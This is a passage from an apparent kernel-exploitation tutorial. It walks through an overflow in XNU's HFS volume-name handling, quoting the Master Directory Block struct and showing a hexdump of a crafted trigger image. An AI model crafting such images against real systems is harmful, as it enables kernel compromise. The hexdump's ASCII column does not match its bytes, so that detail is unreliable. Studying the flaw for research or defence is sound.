```
sizeof(UniChar),
    ':', 0);
else
    *actualDsLen = utf8len;
}
return error;
}
```

Now have a look at the definition of the legacy HFS master directory header included as part of the XNU source code in the file /bsd/hfs/hfs_format.h. The master directory block is stored within the third sector of the filesystem and a copy is also stored in the second to last sector:

```
/* HFS Master Directory Block - 162 bytes */
/* Stored at sector #2 (3rd sector) and second-to-last sector. */
struct HFSMasterDirectoryBlock {
    u_int16_t    drSigWord;    /* = kHFSPlusSigWord */
    u_int32_t    drCrDate;    /* date and time of volume creation */
    u_int32_t    drLsMod;    /* date and time of last modification */
    u_int16_t    drAtrb;    /* volume attributes */
    u_int16_t    drNmFls;    /* number of files in root folder */
    u_int16_t    drVBMSt;    /* first block of volume bitmap */
    u_int16_t    drAllocPtr;    /* start of next allocation search */
    u_int16_t    drNmAlBlks;    /* number of allocation blocks in volume */
    u_int32_t    drAlBlkSiz;    /* size (in bytes) of allocation blocks */
    u_int32_t    drClpSiz;    /* default clump size */
    u_int16_t    drAlBlSt;    /* first allocation block in volume */
    u_int32_t    drNxtCNID;    /* next unused catalog node ID */
    u_int16_t    drFreeBks;    /* number of unused allocation blocks */
    u_int8_t    drVN[kHFSMaxVolumeNameChars + 1]; /* volume name */
    u_int32_t    drVolBkUp;    /* date and time of last backup */
    u_int16_t    drVSeqNum;    /* volume backup sequence number */
...
```

You can see that in the original definition a maximum number of kHFSMaxVolumeNameChars characters are allowed for the volume name. The source code defines this constant as 27. The code does not limit this field in any way, and therefore overlong volume names just get passed through to the Unicode conversion function. With this information you can now create a malicious HFS image that triggers the overflow:

```
$ hexdump -C exploit.hfs
00000000  00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  |................|
*
00000400  42 44 00 00 00 00 00 00  00 00 00 01 00 00 00 00  |BD..............|
00000410  00 00 00 00 00 00 02 00  00 00 00 00 00 00 00 00  |................|
00000420  00 00 00 00 60 41 41 41  41 41 42 42 42 42 43 43  |....AAAA BBBBCC|
00000430  43 44 44 44 44 44 45 45  45 45 45 45 47 47 47 47  |CCDDDEEEEEFFFGGGG|
```